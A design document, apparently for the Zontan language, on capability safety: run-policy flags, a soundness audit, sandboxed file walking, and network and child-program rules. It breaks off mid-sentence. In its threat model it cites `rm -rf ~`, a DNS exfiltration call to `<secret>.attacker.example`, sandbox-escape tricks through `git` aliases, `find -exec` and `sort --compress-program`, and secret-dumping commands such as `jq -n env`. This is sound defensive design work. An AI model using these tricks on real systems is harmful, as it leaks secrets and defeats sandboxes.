# Capability safety: effects as permissions

Matching Go on tokens and speed gives an agent no reason to pick Zontan. This document settles the differentiator:
**reading `main`'s signature tells you everything the program can do, guaranteed**, and a run policy narrows that to
named files, hosts, variables and programs, so a harness or a user can run agent-written code without a container, at 0.001-0.004x a container's start time and
0.03-0.04x its memory (measured: [capability-eval](notes/capability-eval.md) §6.1). One known gap on Linux kernels before Landlock ABI 6: a granted child program can signal other processes of the same user.
Go and Rust cannot promise this, because any dependency can call anything. Zontan can: it has no FFI, no packages
and no `unsafe`, the standard library never runs a program by itself, and every system call goes through the std
runtime. The missing FFI is the reason the guarantee holds.

Decided 2026-11-21. Source syntax and the effect names of SPEC §7 do not change.

Status (2026-11-22): stage 0 done (H1-H4, e365b5f). Stage 1 done on branch `cap1`: flags on `run`, `test`, `build`
(any order before the file), validation, E0302, the policy text as a data constant read through `policy_text()`,
wrappers `checked_*` in `lib/runtime.zt` that codegen calls only when a policy is given (no policy: no wrapper, no
extra code), inherited descriptors close-on-exec, `zontan effects <file.zt>`, `tests/capabilities/` (one `.cmd` file
per case holds the `zontan` arguments; also built for x86-64 by zt-x64-golden). One rule added while implementing:
a run grant matched by name whose path is relative is refused when `Command.dir` is set, since the child would
execute it relative to `dir`. No-policy A/B against 24e8f94: copy 0.99x, read_bytes 1.02x, word_freq 0.99x,
http 1.01x, run_loop 1.00-1.02x, tokenize 1.00x, json 1.00-1.02x (noise of the same build: about 2%).
Stage 1 merged into main as 8b0a466. Stage 2 done: the §4.3 walk in `lib/runtime.zt` (`free_walk`, `go_walk`, a port
of Go 1.24 `doInRoot` pinned in `tools/upstream_sources.txt`), intrinsics `sys_openat`, `sys_openat2`, `sys_stat_at`,
`sys_readlinkat`, `sys_mkdirat`, `sys_unlinkat` on linux-arm64, linux-x86-64 and macos-arm64, file and not-yet-existing
grants, `Command.dir` through the same walk, the scoped run-under-write usage error, `tests/capabilities/` part 2 (a
fixture tree with links in `tests/capabilities/tree`). `bench/perf/scoped_reads` (20000 files, list then read each,
Linux arm64 container, hyperfine 30 runs): no policy 57.3 ms, bare `--allow-read` 56.7 ms, `--allow-read=./orders`
60.1 ms (1.05x), `--allow-read=.` 60.3 ms (1.05x); copy of 2M lines with scoped read and write grants: same minimum as
without a policy. No-policy A/B against 660d02e (14 benches, scoped_reads, copy): all within noise (0.94x-1.03x).
Stage 3 done: every image carries the manifest (§5) as the first item of its data, ELF section `zontan.manifest`,
Mach-O `__DATA,__zt_manifest`, wasm custom section `zontan.manifest`; `policy_text()` returns that same constant;
`zontan effects <binary>` reads the section through the internal `read_executable` and `text_of_bytes` (written when
wasm had no `Bytes`, which it has since 2026-12-11). One change from the plan: the Mach-O section is in `__DATA`, not
`__TEXT`, because the runtime takes and drops references to the manifest string, which writes its reference count.
Stage 4 done: eval task 027-order-prices (the harness runs a task's `POLICY` through `zontan run`), 8 runs: zontan 8/8, 8/8 first
attempt, 0.72x Go output tokens, no policy friction; numbers in goals.md. SPEC core unchanged, so no 019-023 rerun.
Stage 5 done ([sandbox](sandbox.md)): Landlock and a seccomp filter on Linux, `sandbox_init` on macOS, under every
policy, binding the whole process tree; when the kernel layer is unavailable the program still runs but `--allow-run`
programs are not started.
Sources S7, walk part (2026-11-24, [s7-runtime](notes/s7-runtime.md) §5.6 and §8): the Go `os.Root` port is replaced
by Zontan's own walk (one engine with three modes, §4.3), verdicts pinned by `tests/capabilities/matrix` (the golden
job `matrix` on macos-arm64 and linux-arm64), and macOS gains the `O_RESOLVE_BENEATH` shortcut; scoped reads equal to
the port in the container and on macOS, `--allow-read=.` 0.89x on macOS; code +17 KB (a compiler gap, goals.md gap 14).

## Decisions at a glance

| Question | Decision |
|---|---|
| Claim | Compiled from source by a toolchain the runner trusts, a program does only what `main`'s `uses` list names (`zontan test`: the tests' lists), plus the always-allowed actions of §1; under a run policy, only within the policy's grants |
| Protected | host files outside the granted paths, network endpoints and DNS, environment variables, other processes, other programs |
| Out of scope | a malicious toolchain or kernel, binaries the runner did not build, side and covert channels, resource use outside the two run limits (disk space, process count, open descriptors, wall-clock time, kernel memory, child programs), what an allowed endpoint or allowed program does with what it receives |
| Run limits | `--max-memory=<n>k\|m\|g` and `--max-cpu-time=<seconds>`, separate from the policy: heap and stacks of every task together are counted by the runtime and the task aborts at the limit; CPU time by `RLIMIT_CPU` ([run-limits](notes/run-limits.md)) |
| Static soundness | the audit of §2 found four holes, H1-H4; each is fixed in its own commit with a test before the claim is made |
| Granularity | option (b): the runner picks a policy with flags, enforced in the std runtime's syscall wrappers; the source is unchanged. (c) scoped effects in source rejected; (d) an OS sandbox comes later, as defence in depth and to bind child programs ([sandbox](sandbox.md)) |
| Flags | `--sandbox`, `--allow-read[=<paths>]`, `--allow-write[=<paths>]`, `--allow-net[=<hosts>]`, `--allow-env[=<names>]`, `--allow-run[=<programs>]` on `zontan run`, `test` and `build`; Deno's names, so a model guesses them; any `--allow-*` implies `--sandbox` |
| Always allowed under a policy | `io`, `time`, `rand`, `task`, `args()`, `exit()`: they reach nothing outside the program's own process tree |
| Static gate | under a policy, `main` (or a test being run) that declares `fs`, `net` or `process` with no grant of that kind is diagnostic E0302 before anything runs |
| Built programs | `build --allow-*` embeds the policy; the binary always enforces it, and nothing at run time loosens it |
| Visibility | `zontan effects <file.zt or binary>`; a binary carries a `zontan.manifest` section that is also the runtime's policy input, so what is shown is what is enforced (except which desktop profile, [sandbox](sandbox.md) §3.6) |
| Denials | the call fails with the existing error variant, whose payload names the flag to add, and the runtime prints one `zontan: denied ...` line to stderr; `exists`, `is_dir` and `getenv` give `false` / `None` plus that line; never an abort |
| Files | paths resolve beneath each granted root by an `openat` walk (§4.3): `..` and symlinks cannot leave a root |
| Network | checked on the host as the program wrote it, before any DNS query; the TLS server name is that host; listening needs a grant too |
| Programs | denied unless granted; matched against the grants without searching `PATH`; a granted program the policy lets the program write is a usage error; the child sees only the variables the program may read; `LD_*` and `DYLD_*` are refused; an allowed program and its children are bound by the kernel layer ([sandbox](sandbox.md) §1) |
| Tasks, `serve` | forks inherit the policy; a task's result cannot hold a `File`, `Conn` or `Listener` (H4); captured handles stay valid, since `fork` copies descriptors |
| wasm, web | `--sandbox` and `--allow-*` are a usage error with `--target wasm` and `--target web`; a web page instead must not declare `fs`, `env`, `task` or `process` on `main` (E0303) nor call a blocking function (E0304) ([web](notes/web.md) §3.7); a wasm program must not reach a `std.net` socket call (E0304) |

## 1. Claim and threat model

**Writer.** An AI agent writes the program. It may be wrong, or hostile because its context was injected. The claim
holds for the worst program the checker accepts.

**Runner.** A harness, an agent or a user compiles the source with a Zontan toolchain it trusts (`zontan run`,
`zontan test`, or `zontan build` then the binary) and runs it.

**Trusted base.** For memory safety, the list of [memory-safety](notes/memory-safety.md) §8, which is where the lines
are counted: the hardware and the kernel (on macOS libSystem's syscall, pthread and sandbox entry points); the seed
lineage, each seed tied to the one before it by `bootstrap/chain.sh`; the checker of the final IR (`safe_ir.zt` and its
operand table), which decides memory safety on the IR the code generator reads and never compares it with the
source; the code generator's templates, the encoders, the object writers and the x86-64 translator, with register
allocation validated and the rest tested; and the assembly runtime and kernels, tested under the guard-page heap.
The frontend, the optimizing passes, the analyses that remove checks, reference-count insertion and the std bodies
(`lib/`) are not in the list: a bug there is caught by the checker, or the check stays. For the capabilities of this
document the base adds the effect checker and the policy code in `lib/runtime.zt`: the in-process checks bind the
program because it cannot reach a system call except through the runtime (`std.native` is importable only by the
embedded std bodies (H1), handles cannot be forged (H3, H4)), and a std body that misuses a capability is an
effect-checker or policy bug, not a memory-safety one. Not covered: side channels, resource exhaustion, and the
fail-stop of memory-safety §3's walks. The std bodies' own unchecked calls, audited call site by call site in
[native-audit](notes/native-audit.md), are history for the memory-safety claim and still the record of what each
primitive may do.

**Protected.** Host files outside the granted paths, for reading and for writing. The network: which endpoints the
program connects to or listens on, and which names it resolves (a DNS query is itself a channel out). Environment
variables, where secrets live. Other processes (signals) and other programs (execution).

**Always allowed.** Computing, allocating, running forever; writing an abort report with any text to its own stderr
and exiting with 1 (`unreachable("...")` is pure); the runtime reading the arguments and environment at start;
`io` (the runner's stdin, stdout and stderr); `time` and `rand`; `task` (forks of the same program under the same
policy, and `stop` only reaches the program's own tasks); `args()` and `exit()`.

**Out of scope.**
- A malicious compiler, seed or kernel; binaries the runner did not build. The manifest of a binary describes what
  the toolchain that built it enforces; it is not an attestation of a binary from elsewhere.
- Side channels (timing, cache) and covert channels (exit codes, output volume, CPU use).
- Resource exhaustion beyond the two run limits of §4.9: disk space, process count, open descriptors, wall-clock time
  (`timeout` and cgroups are the tools), kernel memory for sockets and threads, and child programs started under
  `--allow-run`. `ulimit -v` is not the tool for memory: a Zontan program maps 2 GB at start to align its 1 GB stack,
  so every program dies at start under 2 GiB on Linux, and macOS refuses the value; a cgroup `memory.max` works on
  Linux where the runner has systemd, and kills without a message.
- What an allowed endpoint does with what it receives. A granted CDN, proxy or open redirect relays to anywhere
  (domain fronting over a `Host` header works on some CDNs): the policy bounds endpoints, not content.
- What an allowed program does with what the kernel layer lets it reach (`--allow-run`): since stage 5 it and
  everything it starts are bound to the read and write grants, the system set (programs, libraries, `/etc`, four
  devices) and the network of [sandbox](sandbox.md) §3.5 (a desktop build adds the rules of §3.6), so steering it into running others
  (`git -c alias.x='!sh'`, `find -exec`, `sort --compress-program`) gains no authority. Host names, environment
  variables and the program list stay runtime-only: the kernel layer cannot scope them.

**Compared with other languages.**

| | Bound from the source | Run-time scoping | Child programs | Escape hatches |
|---|---|---|---|---|
| Go | none: any package may call `os/exec`, `net`, `syscall`, `unsafe`, cgo | none in the language: containers, seccomp, Landlock through libraries | not bound | `unsafe`, cgo, `syscall` |
| Rust | none | none | not bound | `unsafe`, FFI; build scripts and proc macros run code at compile time |
| Deno | none: permissions belong to the process, not to functions | `--allow-read/-write/-net/-env/-run`, checked in the runtime | not bound | `--allow-ffi`, `--allow-run`, native addons |
| Node | none | `--permission --allow-fs-read/...`, documented as a seat belt, not a boundary against malicious code | not bound | native addons, `--allow-child-process` |
| Zontan | `main`'s `uses` list, checked by the compiler | Deno's flags, enforced in the std runtime | bound by the kernel layer (stage 5) | none: no FFI, no `unsafe`, std never shells out; `process` is the one door and it is denied under a policy unless granted |

## 2. Soundness audit of SPEC §7 (2026-11-21)

Every way a program might act without the effect showing on `main`, each run as a probe program with `bin/zontan`
at e65ea09:

| Probe | Result |
|---|---|
| A user file at `<std>/main.zt` imports `std.native` and calls `sys_write` from a pure function (`zontan run '<std>/main.zt'`) | **H1**: it ran. The importer check compared the importer's directory with the string `<std>` |
| `import std.env (exec)`, then `exec(image, args)` in a function with `uses env` | **H2**: accepted; `exec` (undocumented, used by `zontan run`) replaces the program with any image and needed only `env` |
| `Conn { fd: 0, peer: "x" }` then `read` in a function with `uses net` | **H3**: it read stdin, an `io` resource, under `net`; any descriptor number can be forged, also through field assignment (`c.fd = 0`) |
| `Listener { fd: 0, port: 1 }` then `accept` | **H3**: accepted |
| `stop(Task { pid: <another process> })` | not a hole: aborts with `task N was already waited for or stopped`, because `stop` and `wait` look the pid up in the task table first |
| `Task[List[Bytes]] { pid: real.pid }` for a task whose result is an `Int`, then `wait` | **H3**, memory safety: `decoded 7 items`; the decoder trusts the type (`task_skip` scans past the text, `raw_byte_slice` reads out of bounds) |
| A task whose result holds a `Conn` or a `File` | **H4**: the parent gets the child's descriptor number, which in the parent is closed (EBADF, as probed) or another open file |
| `pub fn printer() -> fn(Str) -> Unit { print }` (naming an effectful function in a pure function) | sound: E0300 |
| `const SHOW: fn(Str) -> Unit = print` | sound: E0235 |
| `requires exists(path)` on a pure function | sound: E0300 |
| A private `make()` returns a lambda that prints; a pure `pub fn` calls `make()` and the lambda | sound: E0300 on the `pub fn`. Private functions' effects are inferred to a fixpoint, lambdas included (`check.zt` `infer_private_effects`) |
| `spawn(fn() { read_file(...) })` in a function with `uses task` | sound: E0300 |
| `serve(l, 1, handle)` where `handle` needs `fs`, in `main` with `uses net` | sound: E0300 |
| `import std.io (read_lines)` then `read_lines(path)` | sound: E0221 (overloads never merge across modules) |
| A user module `native.zt` with `pub fn sys_exit(code: Int) -> Unit {}` | sound: an ordinary function; intrinsics are `OriginBuiltin` only |
| A test without `uses` calling `read_file` | sound: E0300 (`tests/errors/e0300_test.zt`) |
| `unreachable("pure code reports: ${secret}")` in a pure function | by design: stderr and exit 1 (§1, always allowed) |
| `run("sh", ["-c", "echo $SECRET; ls /dev/fd"])` with a descriptor 3 inherited from the runner | by design ([process](process.md) §2): the child gets the whole environment; the runtime's own descriptors are close-on-exec, but descriptors inherited from the runner reach the child (stage 1 marks them close-on-exec under a policy) |
| wasm host imports (`write read exit trace arg_* open read_fd write_fd close fchmod exec spawn_test wait_test clock entropy access mkdir unlink rmdir getdents`) | reached only through builtins carrying the same effects; wasm has no `net` or `task`, and of `process` only `exec`, which `lib/wasm_host.zt` implements (H2 applies there too) |
| web host imports (`web_apply web_park web_fetch web_timer web_focus web_listen web_item_* web_path web_go web_title web_read web_send`) | reached only through `std.web` (effects `web`, `net`, `time`, `js`); the engine's host (`lib/wasm_host.zt`) plays a script against a reference DOM and touches no file, socket or variable; a browser host (stage 4) gives the page only what the browser gives any page |
| A field of a real `Conn` passed as `mut` (`zero(mut c.fd)`) | **H3**: accepted, a second way to rewrite a descriptor number (found by the design review) |

Further findings, not holes:
- SPEC §7 says "a function without `uses` is pure"; the checker infers the effects of private functions, and only
  `pub fn`, `main` and tests must declare them. Inference also widens a private function's own `uses` list, so the
  lists that bound anything are those of `pub fn`, `main` and tests. SPEC §7 now states this rule.
- `env` covers `args`, `exit` and `getenv`, so every CLI declares it and `env` on `main` says nothing about secrets.
  The policy scopes `getenv` by name (§4.4) instead of splitting the effect.
- The runtime reads `/etc/hosts` and `/etc/resolv.conf` (through `read_file_result`, the same function as
  `read_file`), looks up `PATH` (through `getenv_result`) and tests paths (`path_exists`, inside `make_dir` and
  `list_dir`) on the program's behalf. These inputs belong to the runner, so the checks sit at the entry points the
  program's calls reach, never in primitives the runtime shares (§4.8).

### Fixes

| Hole | Fix | Commit |
|---|---|---|
| H1 | A module may import `std.native` or `std.tls*` only when its path and its text are exactly one of the embedded std bodies (`check.zt` `is_embedded_std`); test in `compiler/check.zt` | 4d72247 |
| H2 | `exec` needs `process` (`lib/std/env.zt`); `compiler/zontan.zt`'s `main` declares `process`; fixture `tests/errors/e0300_exec_process.zt`. The seeds predated the `process` effect and were refreshed first (a9abf15) | 4fb95cd |
| H3 | `Conn`, `Listener` and `Task` are handles like `File`: a literal outside internal modules (those importing `std.native`: the std bodies and the runtime) is E0247 (`` `Conn` cannot be built; get one from `connect` or `accept` ``); a place that goes through a handle's field cannot be assigned or passed as `mut`, also as a receiver (E0234); reading every field stays allowed. `==` and `to_str` are unchanged (the TLS stages decide them for `Conn`). `Builtins` gains the handle ADT ids; `tests/net/net_echo.zt` stops building a `Conn` | 6ef89bb |
| H4 | A task's result cannot hold a `File`, `Conn` or `Listener`: E0224 (`spawn` works on types without functions, files, connections, listeners, children, UDP sockets or shared states in them). `Task` stays sendable ([concurrency](concurrency.md)): a child clears its task table and `wait`/`stop` abort on an unknown pid. Streams already get E0247 | 082717b |

## 3. Granularity: approaches considered

1. **(a) Static coarse effects only, as today.** Sound once H1-H4 are fixed, and enough for programs that declare only
   `io`, `time`, `rand` or `task`: a harness can run those as they are. Not enough for the programs agents mostly
   write: `uses fs` is the whole file system with the runner's permissions, so `rm -rf ~` is in reach.
2. **(b) Runner-chosen policy, enforced in the std runtime (chosen).** The source stays as it is, so the writer pays
   no tokens; the party that needs the guarantee (the runner) chooses the scopes; the checks sit in a dozen runtime
   functions that every system call already passes through. It cannot bind programs started through `process`,
   which is why `--allow-run` is explicit and stage 5 exists.
3. **(c) Scoped effects in the source** (`uses fs("./data")`). Rejected: every writer pays tokens for it, against the
   rule that a target is never met by a rule the writer must plan around; the writer does not know the runner's
   directories, which often come from the arguments; and the runner would still have to check what the source claims.
4. **(d) An OS sandbox** (Landlock and seccomp on Linux, a sandbox profile on macOS). Binds child programs and
   survives compiler bugs, but it cannot scope host names (Landlock scopes TCP ports, from Linux 6.7), environment
   variables or the static effects, its denials are a bare `EACCES` that tells an agent nothing, and a container's
   seccomp profile or an old kernel can make it unavailable. It is the right second layer, not the first:
   stage 5.

## 4. The run policy

### 4.1 Flags

```
zontan run   [--sandbox] [--allow-read[=<paths>]] [--allow-write[=<paths>]] [--allow-net[=<hosts>]]
             [--allow-env[=<names>]] [--allow-run[=<programs>]] [--allow-desktop] [--allow-keys]
             [--allow-smc[=<keys>]] [--no-opt] [--session] <file> [args...]
zontan test  (the same flags) <file> [--json]
zontan build (the same flags) <file> [-o <out>] [--target ...] [--no-opt] [--test]
```

- No flag: no policy, today's behaviour; `main`'s `uses` list is the bound.
- `--sandbox` turns the policy on with no grants. Any `--allow-*` flag turns it on too.
- Each `--allow-*` takes a comma-separated list after `=`, or nothing for "every one of that kind". Flags repeat:
  `--allow-read=./a --allow-read=./b` equals `--allow-read=./a,./b`.
- `--allow-read=<paths>`: read files, list directories, `exists`, `is_dir`, `stat`, `lstat`, `read_link`, beneath each path.
  `--allow-write=<paths>`: `write_file`, `write_bytes`, `create`, `append_file`, `make_dir`, `remove_file`,
  `remove_dir`, `set_mode`, `set_modified`, `symlink`, `rename` (both names; the source must also be readable when `--allow-read` names paths) and the
  undocumented `write_executable`, beneath each path.
  Writing does not imply reading, as in Deno. A path is a directory (everything beneath it) or a file (that file);
  relative paths are relative to the directory the program starts in; a granted path may not exist yet, and then
  the program may create it.
- `--allow-net=<hosts>`: `connect`, `connect_tls`, `http_get`, `http_post`, `http_request` (and their twins
  `http_get_bytes`, `http_post_bytes`, `http_request_bytes`), `listen`, `udp_connect`, `send_to` and `udp_bind` to each
  `host` or `host:port`. A host is a name (case-insensitive, a trailing `.` ignored), an IPv4 address or a bracketed
  IPv6 address; without a port every port is allowed. There are no wildcards. A grant does not say TCP or UDP.
  `unix:<path>` grants `connect_unix` and `listen_unix` on that one socket path, compared as text after dropping `.`
  and empty components; neither a bare `--allow-net` nor any file grant reaches a unix socket, and a unix grant
  beneath an `--allow-write` grant is a usage error (the program could put another socket in its place).
- `--allow-env=<names>`: `getenv` of each name (exact, case-sensitive).
- `--allow-run=<programs>`: `run` of each program: a name looked up in the start `PATH`, or a path.
- `--allow-desktop`: the menu bar item, the window and its page messages, `front_app` (`std.desktop`).
  `--allow-keys`: `watch_keys`, `replace_key`, `press`, so the keys typed into every application. Neither takes a
  list (`--allow-keys=x` is a usage error), and one does not imply the other: a program with a menu bar item and a
  window is not let read the keyboard. `std.desktop` runs for real on `macos-arm64` (keys, the menu bar item, the front
  application and the window) and against the reference session (`--session`) on every host; the window's network limit
  is a userland one, see [sandbox](sandbox.md) §3.6. Through the user's hands a window's page reaches the pasteboard (a
  copy made inside a click) and, without `--sandbox`, the system's `Services` menu, which can hand selected text or a
  link to any installed service, also one that opens an address (its entries were not probed). So "cannot send what is
  typed anywhere" holds for what the program and its page do by themselves, not for what the user chooses from that menu.
  Under `--sandbox` a program that reaches `open_window` carries one IOKit rule more, and its `run` children inherit
  it: with `--allow-run`, any child, a stock interpreter included, can open the surface client (measured), through
  which native code reads other processes' global surfaces (measured with a C probe; [sandbox](sandbox.md) §3.6).
  The children also inherit the window's WebKit service lookups, so one that loads WebKit could reach the network
  through WebKit's networking process without `--allow-net` (argued, not tested). Programs that never reach
  `open_window` carry neither.
- `--allow-smc=<keys>`: `read_smc_key` and `write_smc_key` (`std.smc`) of each key, four printable ASCII bytes
  compared exactly; a listed key may be read and written, a bare flag means every key. An item of another shape is a
  usage error (`zontan: --allow-smc=bfD: an SMC key is four characters, each a printable ASCII byte`, exit 2), so a
  key that holds a comma is reached by the bare flag only. With root, `smc` over every key changes how the machine
  charges, cools and powers itself: list the keys. `--allow-smc` with `--allow-run` is a usage error (`zontan:
  --allow-smc with --allow-run: a child keeps the SMC rule of the sandbox and no key list binds it`): a child keeps
  the profile's SMC rule and no key list binds it ([sandbox](sandbox.md) §3.7). Only `macos-arm64` has an SMC; on
  every other target both functions return `Err(SmcUnavailable)`, policy or not.
- The effect `js` has no flag: a web page has no policy, and a session only prints. It bounds what a page sends to
  its script; what comes in is not bounded (`listen` on a `js:` name hears the same texts), `listen_js` is the
  declared way.
- A policy for a wasm program (`build --target wasm` or `--target web`, or `run` and `test` where the host has no
  native target) is a usage error, exit 2: wasm is frozen and its host imports have no checks; a web page is bounded
  by the web gate (E0303, E0304) and by the browser instead.
- The policy is fixed when the program starts; no function reads, widens or narrows it.

Examples:

```
zontan run --allow-read=./in --allow-write=./out main.zt in/orders.json
zontan run --allow-net=api.example.com:443 --allow-env=API_TOKEN sync.zt
zontan run --sandbox stats.zt < data.csv
zontan build --allow-read=/srv/data --allow-net=127.0.0.1:8080 server.zt -o server
```

### 4.2 Static gate

Under a policy, `zontan run`, `test` and `build` check the declared effects against the grants before compiling
anything to run: `main` (for `test`, each test that runs) declaring `fs` with neither `--allow-read` nor
`--allow-write`, `net` without `--allow-net`, `process` without `--allow-run`, or `smc` without `--allow-smc`, is an error at the `uses` clause:

```
main.zt:12:42: error[E0302]: `main` uses `net`, which this run does not allow: add `--allow-net=<host>` to the command, or remove the `net` calls (§7)
```

Running it anyway would only fail at the first call, possibly after half its writes. `env`, `io`, `time`, `rand` and
`task` never trip the gate. Grants for effects the program does not declare are accepted silently. Under
`zontan test`, one test tripping the gate stops the whole run, as any diagnostic does.

### 4.3 Files

- Roots are identified by device and inode, taken when each grant is opened, not by path text: a grant written
  through a symlink (`/tmp` is `/private/tmp` on macOS) or as a shell's logical `$PWD` still matches.
- A request is walked from the start directory (relative path) or `/` (absolute path), one component at a time with
  `openat(..., O_NOFOLLOW)`, the walk expanding symlinks itself, at most 40 of them (Linux's limit). Before a root,
  `..` opens the physical parent and every link is followed, the last one included, whatever the operation; reaching
  a root (by device and inode) switches to the rules beneath it: `..` goes back the way the walk came and cannot
  climb above the root, a link is followed only while its target stays beneath it (an absolute target is an escape),
  and the last component is acted on by name: opens (read, list, write, append, create) and status calls follow a
  final link, make-directory and the two removals act on the name itself, and so do `lstat`, `read_link`, `symlink` and `rename`, which
  before a root deny a final link instead of following it. A trailing `/` or `/.` makes the last name a
  directory to enter; a final `..` names the directory it lands on, in its own parent. A request that never reaches a
  root, or leaves it, is denied with the same message whatever exists outside, so a denial reveals nothing. The check
  and the use are the same system calls, so nothing can swap a component between them. `..` after a link is
  physical (`a -> b/..` with `b -> x/y` reaches `x`), as in both kernels' beneath modes and Go 1.26's `os.Root`.
- A file grant is its parent directory with only that name allowed. A grant that does not exist yet is its deepest
  existing ancestor with only the missing tail allowed beneath it (fixed when the grant is opened), so
  `--allow-write=./out` lets the program create `out` and nothing else in `.`. Once the walk takes such a name, it
  keeps the names it enters and checks them against the tail at each step (a link's target replaces the link's name,
  `..` drops the last name and cannot go above the ancestor); make-directory and status calls may stop on a prefix of
  the tail, so `make_dir` can create it, every other operation only on the tail itself or, for a missing tail,
  beneath it.
- `rename` lets a task move a directory while another task walks through it, which is why the check and the use
  are the same descriptors rather than "resolve, compare, then open". `rename` walks each name once to its final
  directory and name and renames on those descriptors; the start directory and its ancestors cannot be moved under a
  file scope, since `..` from the start directory would then leave the root (`docs/fs_env.md`).
- Beneath a root the walk holds at most 32 descriptors of the directories it entered; a `..` onto a closed one
  re-opens it from the nearest held ancestor through the recorded names, with O_NOFOLLOW, so a deep path cannot
  exhaust descriptors. A re-opened directory is reached as it was entered and stays beneath the root; a concurrent
  rename can make it another directory beneath the root, never one outside.
- Programs cannot change directory (`Command.dir` affects only the child), so a relative path keeps its meaning for
  the whole run.
- Root descriptors are opened once, before the first file call, and are close-on-exec; forked tasks share them.
- Consequence: with `--allow-read=.,../data`, the relative `../data/x` is denied, since the
  walk stands on `.` (a root) first and `..` would leave it; `/abs/path/data/x` is allowed. Before a root is reached,
  `..` is the physical parent, as the kernel would resolve it.
- Two shortcuts keep the walk at the cost of one open per file (§7): each root also records the directory it was found
  in and its name there, and a walk standing on that directory with that next component takes the root's descriptor
  instead of opening and checking the component (a concurrent rename of a root by another process can make an old
  name still reach the root; nothing outside a root becomes reachable). Once the walk stands on a root without a
  not-yet-existing tail, a file open is one kernel open of the rest beneath it, tried once per request: Linux
  `openat2(RESOLVE_BENEATH | RESOLVE_NO_MAGICLINKS)`, macOS `openat(O_RESOLVE_BENEATH)`. When the start directory is
  beneath such a root, or the first component of a relative path names one, that open comes before any walk state is
  built. macOS enables it after one probe per run (`openat("/", O_DIRECTORY | O_RESOLVE_BENEATH)` from the current
  directory must fail with `ENOTCAPABLE`; a kernel that ignored the flag would open `/`). Both kernels resolve `..`
  physically, as the walk does; any failure (`ENOSYS` or `EPERM` on Linux before 5.6 or under a filter, an escape,
  `ELOOP` on a link) falls back to the component walk, whose answer is the one returned.
- The verdicts are pinned by `tests/capabilities/matrix` (19 operations, 104 paths, 16 policies, on macOS and
  Linux).

### 4.4 Environment

`getenv(name)` returns `None` unless `name` is granted. `args()` and `exit()` are always allowed. Under a policy a
child of `run` gets only the variables the program may read, plus the `Command.env` entries: an allowed `jq` would
otherwise print every secret (`jq -n env`). Runners that want `git` to find its helpers grant `--allow-env=PATH,HOME`,
or the program sets them in `Command.env`.

`wait_signal` and `wait_signal_within` are always allowed too: receiving a signal reaches nothing outside the process
([os-primitives](notes/os-primitives.md) §1.2). The `std.io` terminal functions (`raw_mode`, `read_key`,
`read_key_within`, `terminal_size`) are `io` and need no grant; they act on the program's own standard streams.

### 4.5 Network

- The host is checked as written, before any DNS query, so a denied name never reaches a resolver
  (`connect("<secret>.attacker.example", 80)` asks nobody). A granted name is trusted to resolve wherever DNS says.
- Every loopback name or address (`localhost`, `*.localhost`, `127.0.0.1`, `[::1]`) is one host for matching, a
  policy choice: they all name this machine (the resolver maps the names to `127.0.0.1` itself, RFC 6761).
- Addresses compare in parsed form, so `[0:0:0:0:0:0:0:1]` equals `[::1]`. `listen(host, 0)` (any free port)
  matches only a grant without a port.
- `listen(host, port)` is checked the same way, so binding `0.0.0.0` needs `--allow-net=0.0.0.0` (or bare
  `--allow-net`); `accept`, `read`, `write` and `serve` act on handles the program already holds.
- UDP: `udp_connect` and every `send_to` are checked on the host as written, before any DNS query; `udp_bind` is
  checked as `listen`; `send` and `receive_from` act on a socket the program holds.
- Unix sockets (`unix:<path>` grants): a denial names the grant to add (`zontan: denied app.sock: needs
  --allow-net=unix:app.sock`). On Linux, Landlock cannot limit `connect` on a pathname socket, so under a unix grant
  the programs of `--allow-run` are not started ([sandbox](sandbox.md) §5, [os-primitives](notes/os-primitives.md) §3.5).
- TLS ([tls](tls.md), stage T5): `connect_tls(host, port)` and `https://` URLs reach the network through the
  same check on `host` (`checked_connect_tls`, `checked_http_request`), and the handshake uses that same
  `host` as the server name and for certificate verification, so a granted name reaches only a server holding a
  certificate for it. `set_ca_certs` only changes whom this process trusts and needs no grant.
- `http_get`, `http_post`, `http_request` and their twins do not follow redirects. `http_follow` and
  `http_follow_bytes` do ([net](net.md) "Redirects"), and make each hop a new checked request: a hop to a host that is
  not granted is denied like a direct call, and nothing is sent to it or to a resolver.

### 4.6 Programs

- `run` is denied unless the program is granted, and under a policy it never searches `PATH` or tests paths outside
  the grants (that would tell the program which files exist). Once, before the first `run`, each `--allow-run` name
  is looked up in the start `PATH` (absolute entries only, as [process](process.md) §2); a path entry stays as
  written. At `run`, a `program` without `/` matches the grant with that last component (the first in grant order)
  and the child executes the grant's path; a `program` with `/`, joined to `dir` when relative, must equal a path
  grant as text after dropping `.` and empty components. Symlinks are not resolved: on busybox `/bin/sh` and
  `/bin/wget` are links to one binary, and granting `sh` must not grant `wget`. A `PATH` in `Command.env` changes
  nothing.
- A run grant the policy lets the program write is a usage error (`--allow-run=./bin/tool` with
  `--allow-write=./bin`, or with a bare `--allow-write`): the program could replace it with its own code.
- `Command.dir` is checked like a file request (it must lie within a read or write grant); otherwise `run` is denied.
- `Command.env` entries that set `LD_*` or `DYLD_*` are refused under a policy: they load code into an allowed
  program.
- The child's environment is §4.4's. It starts with descriptors 0, 1 and 2 only: under a policy the runtime also
  marks the descriptors it inherited from the runner close-on-exec at start.
- `exec` (undocumented, `process` after H2) is refused under a policy.
- `start` and `start_with_input` pass every rule above, as `run` does, and the child is bound the same way.
  `next_event`, `write`, `close_input`, `wait`, `stop` and `send_signal` act on a `Child` the program holds;
  `send_signal` reaches no other process.
- Before stage 5 an allowed program was not bound by the policy. Now it and everything it starts are bound by the
  kernel layer to the read and write grants, the system set and the network ([sandbox](sandbox.md) §1), and in a
  desktop build to the desktop rules of §3.6 as well. Host names,
  environment variables and the program list are still not scoped for them, so grant programs only when the runner
  would run them itself with arguments the program chooses.

### 4.7 Tasks and `serve`

Tasks and `serve` workers are forks: they inherit the parsed policy and the root descriptors and are bound exactly
as their parent. `stop` and `wait` act only on the program's own tasks. `share`, `inspect`, `change`, `wait_until`
and `wait_within` need the effect `task` and nothing else: a `Shared` reaches nothing outside the process, so it is
allowed under every run policy and the manifest does not change; its steps have no effects and hold no handle. Handles a task captures stay valid in it
(`fork` copies descriptors); a task's result cannot hold a `File`, `Conn` or `Listener` (H4).

### 4.8 Where it is enforced

At the entry points the program's calls reach: `read_file`, `read_lines`, `read_chunks`, `read_bytes`, `list_dir`,
`exists`, `is_dir`, `stat`, `lstat`, `read_link` (read); `write_file`, `write_bytes`, `create`, `append_file`, `make_dir`,
`remove_file`, `remove_dir`, `rename`, `set_mode`, `set_modified`, `symlink`, `write_executable` (write), the undocumented `read_executable` (read); `connect`, `connect_tls`, `listen`, `http_*` (net); `getenv`; `run` (both
